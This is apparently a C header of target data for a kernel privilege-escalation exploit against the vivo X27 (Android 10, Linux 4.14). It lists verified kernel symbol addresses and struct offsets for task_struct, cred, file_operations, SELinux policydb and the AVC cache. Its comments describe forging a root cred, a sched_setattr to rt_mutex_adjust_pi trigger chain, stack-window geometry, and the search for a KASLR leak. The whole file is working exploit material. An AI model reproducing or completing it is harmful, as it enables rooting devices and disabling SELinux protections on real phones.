/* target_x27.h — vivo X27 (PD1838, SM6150, Linux 4.14.117-perf+, Android 10)
 *
 * Evidence base: docs/reference/device-x27.md (static recon from the device's
 * own boot.img -> Image -> vmlinux.elf, kallsyms rebuilt).
 *
 * Status legend:
 *   [VERIFIED]  disassembled on this device's vmlinux.elf (address/offset)
 *   [PENDING]   not measured yet on X27 — do not use until checked
 */
#ifndef TARGET_X27_H
#define TARGET_X27_H

#include <stdint.h>

/* ---- kernel identity ------------------------------------------------- */
#define X27_KERNEL_RELEASE          "4.14.117-perf+"
#define X27_KIMAGE_TEXT_BASE_STATIC 0xFFFFFF8008080000ULL /* [VERIFIED] text_offset 0x80000 */
#define X27_KASLR_SLIDE_ALIGN      0x200000ULL            /* arm64 4.14 default */

/* ---- task_struct offsets --------------------------------------------- */
#define X27_TASK_CRED_OFF          0x6A0ULL /* [VERIFIED] copy_creds / commit_creds */
#define X27_TASK_REAL_CRED_OFF     0x850ULL /* [VERIFIED] commit_creds stlr */
#define X27_TASK_FILES_OFF         0x860ULL /* [VERIFIED] exit_files */
#define X27_TASK_FILES_LOCK_OFF    0x8F0ULL /* [VERIFIED] exit_files */
#define X27_TASK_PI_LOCK_OFF       0x8F4ULL /* [VERIFIED] rt_mutex_adjust_pi: add x20,x19,#0x8f4 */
#define X27_TASK_PI_BLOCKED_ON_OFF 0x918ULL /* [VERIFIED] chain: ldr x25,[x19,#0x918] */
#define X27_RQ_CURR_OFF            0x8F8ULL /* [VERIFIED] __schedule (within rq) */
#define X27_TASK_PRIO_OFF          0xA0ULL  /* [VERIFIED] chain: ldr w8,[x19,#0xa0] */
#define X27_TASK_DL_DEADLINE_OFF   0x450ULL /* [VERIFIED] chain: ldr x11,[x19,#0x450] */
#define X27_TASK_USAGE_OFF         0x60ULL  /* [VERIFIED] chain: add x8,x19,#0x60 (task refcount) */
#define X27_TASK_CPU_OFF           0x7CULL  /* [VERIFIED] rt_mutex_setprio: ldr w8,[x20,#0x7c] */
#define X27_TASK_ON_RQ_OFF         0x9CULL  /* [VERIFIED] rt_mutex_setprio: ldp w28,w9,[x20,#0x9c] */
#define X27_TASK_NORMAL_PRIO_OFF   0xA8ULL  /* [VERIFIED] rt_mutex_setprio: ldr w25,[x0,#0xa8] */
#define X27_TASK_SCHED_CLASS_OFF   0xB0ULL  /* [VERIFIED] rt_mutex_setprio: str x8,[x20,#0xb0] */
#define X27_TASK_PID_OFF           0x668ULL /* [VERIFIED] copy_process: str w8,[x19,#0x668] (pid from struct pid->nr); tgid @0x66c */
#define X27_TASK_TGID_OFF          0x66CULL /* [VERIFIED] copy_process: str w8,[x19,#0x66c] */
#define X27_TASK_PI_WAITERS_OFF    0x900ULL /* [VERIFIED] chain: ldr x12,[x19,#0x900] (rb_root.rb_node) */
#define X27_TASK_PI_WAITERS_LM_OFF 0x908ULL /* [VERIFIED] chain: ldr x8,[x19,#0x908] (rb_leftmost) */
#define X27_TASK_PI_TOP_TASK_OFF   0x910ULL /* [VERIFIED] rt_mutex_setprio: str x22,[x20,#0x910] */

/* ---- sched_class tables (link addresses; runtime = link + slide) ------- */
#define X27_FAIR_SCHED_CLASS       0xFFFFFF800940AA20ULL /* [VERIFIED] symtab */
#define X27_RT_SCHED_CLASS         0xFFFFFF800940AB98ULL /* [VERIFIED] symtab */
#define X27_DL_SCHED_CLASS         0xFFFFFF800940AC60ULL /* [VERIFIED] symtab */
#define X27_IDLE_SCHED_CLASS       0xFFFFFF800940A958ULL /* [VERIFIED] symtab */

/* ---- files / fdtable / struct file ----------------------------------- */
#define X27_FILES_FDT_OFF          0x20ULL  /* [VERIFIED] __alloc_fd */
#define X27_FILES_LOCK_OFF         0x80ULL  /* [VERIFIED] __alloc_fd: add x19,x0,#0x80 */
#define X27_FDT_FD_OFF             0x08ULL  /* [VERIFIED] do_dup2 */
#define X27_FDT_CLOSE_ON_EXEC_OFF  0x10ULL  /* [VERIFIED] do_dup2 */
#define X27_FDT_OPEN_FDS_OFF       0x18ULL  /* [VERIFIED] do_dup2 / __alloc_fd */
#define X27_FDT_MAX_FDS_OFF        0x00ULL  /* [VERIFIED] __alloc_fd ldr w25,[x26] */
#define X27_FILE_MNT_OFF           0x10ULL  /* [VERIFIED] do_dentry_open path */
#define X27_FILE_DENTRY_OFF        0x18ULL  /* [VERIFIED] do_dentry_open */
#define X27_FILE_INODE_OFF         0x20ULL  /* [VERIFIED] do_dentry_open str x21,[x19,#0x20] */
#define X27_FILE_FOP_OFF           0x28ULL  /* [VERIFIED] __fput */
#define X27_FILE_COUNT_OFF         0x38ULL  /* [VERIFIED] do_dup2 atomic inc */
#define X27_FOPS_OWNER_OFF         0x00ULL  /* [VERIFIED] misc_open: ldr x0,[x8] (fops_get) */
#define X27_FOPS_UNLOCKED_IOCTL_OFF 0x48ULL /* [VERIFIED] vfs_ioctl: ldr x8,[x8,#0x48]; NULL -> -ENOTTY */
#define X27_FOPS_MMAP_OFF          0x58ULL  /* [VERIFIED] mmap_region: ldr x8,[x8,#0x58]; blr x8 (NO NULL CHECK) */
#define X27_FOPS_OPEN_OFF          0x60ULL  /* [VERIFIED] misc_open: ldr x8,[x22,#0x60]; cbz -> ok */
#define X27_FOPS_RELEASE_OFF       0x70ULL  /* [VERIFIED] __fput ldr x8,[x8,#0x70] */
#define X27_FOPS_FSYNC_OFF         0x78ULL  /* [VERIFIED] 4.14 file_operations layout (owner..check_flags) */
#define X27_FOPS_FASYNC_OFF        0x80ULL
#define X27_FOPS_GET_UNMAPPED_OFF  0x98ULL  /* [VERIFIED] do_mmap: ldr x9,[x9,#0x98] */
#define X27_FOPS_CHECK_FLAGS_OFF   0xA0ULL

/* ---- struct cred (X27: sizeof == 0xB0, cred_init passes 0xb0) -------- */
/* 4.14 layout re-verified against this vmlinux: selinux_cred_prepare uses
 * new/old + 0x78 (kmemdup 0x18), prepare_kernel_cred/put_cred_rcu use
 * user + 0x80, user_ns + 0x88, group_info + 0x90, rcu + 0x98.
 * VIVO EXTENSION: cred + 0xA8 is a RELATIVE relocation to rsc_native_time
 * (0xa06ac80) in init_cred, and the setuid-family syscall path stores the
 * per-uid rsc bucket array there before commit_creds -- a forged root cred
 * must carry 0xa06ac80 + slide at +0xA8 (see device-x27.md §1.5). */
#define X27_CRED_USAGE_OFF         0x00ULL
#define X27_CRED_UID_OFF           0x04ULL
#define X27_CRED_SECUREBITS_OFF    0x24ULL
#define X27_CRED_CAP_INH_OFF       0x28ULL
#define X27_CRED_CAP_PERM_OFF      0x30ULL
#define X27_CRED_CAP_EFF_OFF       0x38ULL
#define X27_CRED_CAP_BSET_OFF      0x40ULL
#define X27_CRED_CAP_AMB_OFF       0x48ULL
#define X27_CRED_JIT_KEYRING_OFF   0x50ULL
#define X27_CRED_SESSION_KEYRING_OFF 0x58ULL
#define X27_CRED_PROCESS_KEYRING_OFF 0x60ULL
#define X27_CRED_THREAD_KEYRING_OFF 0x68ULL
#define X27_CRED_REQUEST_KEY_AUTH_OFF 0x70ULL
#define X27_CRED_SECURITY_OFF      0x78ULL  /* SELinux/Smack task_security_struct * */
#define X27_CRED_USER_OFF          0x80ULL
#define X27_CRED_USER_NS_OFF       0x88ULL
#define X27_CRED_GROUP_INFO_OFF    0x90ULL
#define X27_CRED_RCU_OFF           0x98ULL  /* rcu_head {next, func} */
#define X27_CRED_RSC_TIME_OFF      0xA8ULL  /* [VIVO] per-uid rsc bucket array */
#define X27_CRED_SIZE              0xB0ULL
#define X27_CAP_FULL               0x0000003FFFFFFFFFULL /* CAP_LAST_CAP 37 */
#define X27_SEC_INIT_SID_KERNEL    1u       /* SECINITSID_KERNEL */
#define X27_ROOT_USER              0xFFFFFF800A036ED0ULL /* [VERIFIED] reloc init_cred+0x80 */
#define X27_INIT_USER_NS           0xFFFFFF800A036D18ULL /* [VERIFIED] reloc init_cred+0x88 */
#define X27_INIT_GROUPS            0xFFFFFF800A038518ULL /* [VERIFIED] reloc init_cred+0x90 */
#define X27_RSC_NATIVE_TIME        0xFFFFFF800A06AC80ULL /* [VERIFIED] reloc init_cred+0xA8 (rsc_native_time) */

/* ---- key functions (addresses) --------------------------------------- */
/* commit_creds has NO kallsyms entry on this vendor build; located by
 * disassembly between copy_creds (0x81260d0) and set_security_override. */
#define X27_COMMIT_CREDS           0xFFFFFF8008126248ULL /* [VERIFIED by code] */
#define X27_PREPARE_CREDS          0xFFFFFF8008125F08ULL /* [VERIFIED] symbol */
#define X27_PREPARE_KERNEL_CRED    0xFFFFFF8008126580ULL /* [VERIFIED by code] kmem_cache_alloc(cred_jar); daemon==NULL branch uses init_cred */
#define X27_OVERRIDE_CREDS         0xFFFFFF80081264D0ULL /* [VERIFIED by code] sets current->cred, returns old */
#define X27_REVERT_CREDS           0xFFFFFF8008126500ULL /* [VERIFIED by code] */
#define X27_INIT_CRED              0xFFFFFF800A038520ULL /* [VERIFIED] prepare_kernel_cred(NULL) source */
#define X27_EXIT_FILES             0xFFFFFF80082FFD88ULL
#define X27___ALLOC_FD             0xFFFFFF80082FFDD8ULL
#define X27_DO_DUP2                0xFFFFFF8008300B88ULL
#define X27_DO_DENTRY_OPEN         0xFFFFFF80082D6BC8ULL
#define X27___FPUT                 0xFFFFFF80082DC820ULL
#define X27___SCHEDULE             0xFFFFFF8009318190ULL
#define X27_FIND_TASK_BY_PID_NS    0xFFFFFF8008120DB8ULL
#define X27_FUTEX_WAIT             0xFFFFFF80081D0D28ULL
#define X27_FUTEX_LOCK_PI          0xFFFFFF80081D2198ULL

/* ---- G3 trigger chain: sched_setattr -> rt_mutex_adjust_pi ----------- */
#define X27_SCHED_SETATTR          0xFFFFFF8008138160ULL /* [VERIFIED] symbol */
#define X27___SCHED_SETSCHEDULER   0xFFFFFF8008138180ULL /* [VERIFIED] symbol; calls rt_mutex_adjust_pi at +0x8a0 */
#define X27_SYS_SCHED_SETATTR      0xFFFFFF8008138C80ULL /* [VERIFIED] symbol */
#define X27_DO_SCHED_SETSCHEDULER  0xFFFFFF800813F9F8ULL /* [VERIFIED] symbol */
#define X27_RT_MUTEX_ADJUST_PI     0xFFFFFF800817E270ULL /* [VERIFIED] only caller of the chain */
#define X27_RT_MUTEX_ADJUST_PRIO_CHAIN 0xFFFFFF800817E320ULL /* [VERIFIED] erase @+0x308, reinsert @+0x3d0 */
#define X27_RB_ERASE_CACHED        0xFFFFFF8009307A68ULL /* [VERIFIED] symbol */
#define X27_RB_INSERT_COLOR_CACHED 0xFFFFFF80093078F8ULL /* [VERIFIED] symbol */
#define X27_RB_ERASE               0xFFFFFF8009307538ULL /* [VERIFIED] symbol */

/* ---- misc layer (10:x) ------------------------------------------------ */
#define X27_MISC_MTX               0xFFFFFF800A10DAD0ULL /* [VERIFIED] misc_open mutex_lock */
#define X27_MISC_LIST              0xFFFFFF800A10DAF8ULL /* [VERIFIED] symbol misc_list */
#define X27_MISC_MINORS            0xFFFFFF800A504BA8ULL /* [VERIFIED] symbol misc_minors */
#define X27_MISC_OPEN              0xFFFFFF8008656A70ULL /* [VERIFIED] symbol */
#define X27_MISC_REGISTER          0xFFFFFF8008656760ULL /* [VERIFIED] symbol */
#define X27_MISC_INIT              0xFFFFFF8009C47FD8ULL /* [VERIFIED] symbol */
#define X27_TRY_MODULE_GET         0xFFFFFF80081D7588ULL /* [VERIFIED] misc_open/fops_get */
#define X27_MODULE_PUT             0xFFFFFF80081D6920ULL /* [VERIFIED] misc_open replace_fops */
/* /dev/ashmem: 10:57, crw-rw-rw- root root, u:object_r:ashmem_device:s0.
 * plat_sepolicy.cil: base_typeattr_196 (all domain minus untrusted/ephemeral/
 * isolated/mediaprovider) has { ioctl read write getattr lock append map open }
 * on ashmem_device chr_file; shell is in domain and not in the exclusions. */
#define X27_MISC_DEV_NODE          "/dev/ashmem"
#define X27_MISC_DEV_MINOR         57u

/* ---- VFS helpers (G3 HIT discriminator / crash traps) ---------------- */
#define X27_VFS_IOCTL              0xFFFFFF80082F1220ULL /* unlocked_ioctl==NULL -> -ENOTTY */
#define X27_MMAP_REGION            0xFFFFFF80082A5088ULL /* f_op->mmap NULL is BLR'd: never mmap forged fd */
#define X27_DO_MMAP                0xFFFFFF80082A4BB0ULL
#define X27_INIT_TASK              0xFFFFFF800A000000ULL /* init_thread_union / init_task */

/* ---- pidhash ---------------------------------------------------------- */
#define X27_PIDHASH_GOLDEN         0x61C8864680B583EBULL /* [VERIFIED] find_task_by_pid_ns */
#define X27_PID_HASH_PTR           0xFFFFFF800A2A21C8ULL /* [VERIFIED] pid_hash (pointer global) */
#define X27_PIDHASH_SHIFT          0xFFFFFF800A038314ULL /* [VERIFIED] pidhash_shift */

/* ---- SELinux ---------------------------------------------------------- */
#define X27_SELINUX_ENABLED        0xFFFFFF8009A50EB8ULL /* [VERIFIED] selinux_is_enabled */
#define X27_SELINUX_ENFORCING      0xFFFFFF8009A50EBCULL /* [VERIFIED] enforcing_setup */
/* policydb in BSS, located from security_compute_av (0xffffff8008462b08):
 *   adrp x0,0xffffff800a495000; add x0,x0,#0x390 ... (sidtab search)
 *   adrp x24,0xffffff800a495000; add x24,x24,#0x178  (policydb base)
 *   add x0,x24,#0x1c0; ldr w1,[ctx,#8](type); bl ebitmap_get_bit
 * => policydb.permissive_map.node @ +0x1c0, .highbit(u32) @ +0x1c8.
 * ebitmap node layout (from ebitmap_get_bit 0xffffff8008459b28):
 *   +0x00 next, +0x08 maps[6] (6*64 bits = window 0x180), +0x38 startbit. */
#define X27_POLICYDB               0xFFFFFF800A495178ULL /* [VERIFIED] policydb */
#define X27_PD_PERM_NODE           0xFFFFFF800A495338ULL /* [VERIFIED] &policydb.permissive_map.node */
#define X27_PD_PERM_HIBIT          0xFFFFFF800A495340ULL /* [VERIFIED] &policydb.permissive_map.highbit */
/* avc cache (from avc_lookup 0xffffff8008449fe0):
 *   adrp x9,0xffffff800a48e000; add x9,x9,#0xc78 -> slots[512] hlist heads,
 *   hash = (ssid ^ (tsid<<2) ^ (tclass<<4)) & 0x1ff, node at head - 0x28. */
#define X27_AVC_CACHE              0xFFFFFF800A48EC78ULL /* [VERIFIED] avc_cache (slots[512]) */
#define X27_AVC_SLOTS              0xFFFFFF800A48EC78ULL
#define X27_SECCLASS_CAPABILITY    5u                   /* SECCLASS_CAPABILITY: kernel avc class-name
                                                           table 0xffffff800a09af28 stride 0x110 (1-based),
                                                           entry 5 = 'capability' (58 is cap_userns, 59 cap2_userns;
                                                           cred_has_capability 0x8454528/0x845452c: initns=1
                                                           cap<32 -> tclass=5, initns=0 -> 58.  Note device
                                                           /sys/fs/selinux/class/capability/index=4 shows the
                                                           policy-side value, not the avc tclass!) */
#define X27_INIT_SID_KERNEL        1u                   /* SECINITSID_KERNEL -> u:r:kernel:s0 */
/* type values parsed from device /sys/fs/selinux/policy (x27_policy.bin,
 * length-prefixed type symtab records: u32 len, u32 value, 1, 0, name) */
#define X27_TYPE_KERNEL            679u  /* [VERIFIED] name "kernel"; initial SID 1 -> u:r:kernel:s0 */
#define X27_TYPE_SHELL             1054u /* [VERIFIED] name "shell"; /proc/self/attr/current of adb shell */

/* ---- futex ------------------------------------------------------------ */
#define X27_FUTEX_WAIT_FRAME       0x130ULL /* [VERIFIED] futex_wait sub sp */
#define X27_FUTEX_LOCK_PI_FRAME    0x180ULL /* [VERIFIED] futex_lock_pi sub sp */
#define X27_FUTEX_HASHSIZE         0xFFFFFF800A00E180ULL /* [VERIFIED] futex_init store */

/* ---- stack-window geometry (static disassembly; runtime perf blocked) -- */
#define X27_S_FRAME_SIZE           0x140ULL /* vectors+0x408 sub sp,#0x140 */
#define X27_G3_W_SIZE              0x108ULL /* IPv4 MCAST_JOIN_SOURCE_GROUP copy */
#define X27_IPV4_W_DEPTH           0x210ULL /* W = E - 0x210 (do_ip_setsockopt) */
#define X27_WAITER_DEPTH           0x190ULL /* rt_mutex_waiter = E - 0x190 */
#define X27_WAITER_AT_W            0x080ULL /* waiter = W + 0x80, domain [0x80,0xD0) */
#define X27_DO_FUTEX_FRAME         0x1F0ULL /* contains inlined requeue-pi */
#define X27_DO_FUTEX_Q_OFF         0x058ULL /* futex_q local: do_futex sp+0x58 */
#define X27_DO_FUTEX_WAITER_OFF    0x0D0ULL /* rt_mutex_waiter: do_futex sp+0xd0 */
#define X27_SYS_FUTEX_FRAME        0x070ULL
#define X27_SYS_SETSOCKOPT_FRAME   0x050ULL
#define X27_SOCK_COMMON_SS_FRAME   0x010ULL
#define X27_UDP_SETSOCKOPT_FRAME   0x010ULL
#define X27_IP_SETSOCKOPT_FRAME    0x030ULL
#define X27_DO_IP_SETSOCKOPT_FRAME 0x190ULL
#define X27_DO_IP_COPY_BUF_OFF     0x020ULL /* do_ip_setsockopt sp+0x20 */

/* ---- pending (static analysis, stage 03) ------------------------------ */
/* 1. Kernel-address / stack leak: every unprivileged channel probed on the
 *    device is closed (device-x27.md §1.4): perf_event_open EACCES
 *    (paranoid=3), /proc/kallsyms + kptr_restrict + dmesg_restrict denied,
 *    /proc/modules and /proc/net pointers zeroed, sysfs module sections
 *    0400 root, tracefs/debugfs denied, /proc/timer_list root-only, no
 *    pstore, device-tree kaslr-seed denied, /dev/kmsg 0600, wchan/stat 0.
 *    Slide + stack base (W) are therefore UNKNOWN at runtime: S2 stamp and
 *    S3/G4 are blocked until a new leak primitive is found; only the S1
 *    canary (no kernel pointer) can be run on device.
 * 2. RW alias channel (item #9) still open.
 * 3. Cred + 0xA8 (vivo rsc bucket pointer) reader not located yet.
 */

#endif /* TARGET_X27_H */
